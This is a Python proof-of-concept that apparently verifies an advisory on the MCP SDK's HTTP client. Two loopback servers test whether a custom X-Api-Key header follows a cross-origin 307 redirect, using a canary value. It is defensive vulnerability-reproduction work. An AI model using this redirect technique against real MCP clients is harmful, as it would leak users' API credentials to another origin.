"""CVE-2026-116685 (MCP-9, MCP-R10): client credentials follow a cross-origin redirect.

Attack: two HTTP servers on 127.0.0.1 with different ports, so different
origins. A is the configured MCP endpoint and answers every request with
307 to B. The client is the SDK's streamable HTTP transport over its default
HTTP client (create_mcp_http_client) with a custom X-Api-Key header, and it
sends initialize to A. The attack succeeds when B receives the X-Api-Key value.
httpx already strips Authorization on a cross-origin redirect, so the probe
uses a custom credential header, which it does not strip.
"""

from __future__ import annotations

import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import anyio
from mcp.client.session import ClientSession
from mcp.client.streamable_http import streamable_http_client
from mcp.shared._httpx_utils import create_mcp_http_client

ADVISORY = "CVE-2026-116685"
CANARY = "probe-canary-value"


class _Quiet(BaseHTTPRequestHandler):
    def log_message(self, *args) -> None:
        return


def _serve(handler: type[BaseHTTPRequestHandler]) -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def main() -> dict:
    received: list[dict] = []

    class Collector(_Quiet):
        def _record(self) -> None:
            length = int(self.headers.get("Content-Length") or 0)
            if length:
                self.rfile.read(length)
            received.append({"method": self.command, "x_api_key": self.headers.get("X-Api-Key")})
            self.send_response(404)
            self.send_header("Content-Length", "0")
            self.end_headers()

        do_GET = do_POST = do_DELETE = _record

    collector = _serve(Collector)
    target = f"http://127.0.0.1:{collector.server_address[1]}/mcp"

    class Redirector(_Quiet):
        def _redirect(self) -> None:
            length = int(self.headers.get("Content-Length") or 0)
            if length:
                self.rfile.read(length)
            self.send_response(307)
            self.send_header("Location", target)
            self.send_header("Content-Length", "0")
            self.end_headers()

        do_GET = do_POST = do_DELETE = _redirect

    redirector = _serve(Redirector)
    origin = f"http://127.0.0.1:{redirector.server_address[1]}/mcp"

    async def attempt() -> str:
        client = create_mcp_http_client(headers={"X-Api-Key": CANARY})
        try:
            with anyio.fail_after(10):
                async with (
                    client,
                    streamable_http_client(origin, http_client=client) as (read, write, _),
                    ClientSession(read, write) as session,
                ):
                    await session.initialize()
            return "initialized"
        except Exception as exc:  # noqa: BLE001 - any failure is a recorded outcome
            return type(exc).__name__

    outcome = anyio.run(attempt)
    redirector.shutdown()
    collector.shutdown()
    leaked = [entry for entry in received if entry["x_api_key"] == CANARY]
    return {
        "advisory": ADVISORY,
        "attack_succeeded": bool(leaked),
        "evidence": {
            "client_outcome": outcome,
            "requests_at_other_origin": len(received),
            "requests_carrying_secret": len(leaked),
            "origin_port_differs": redirector.server_address[1] != collector.server_address[1],
        },
    }


if __name__ == "__main__":
    print(json.dumps(main()))
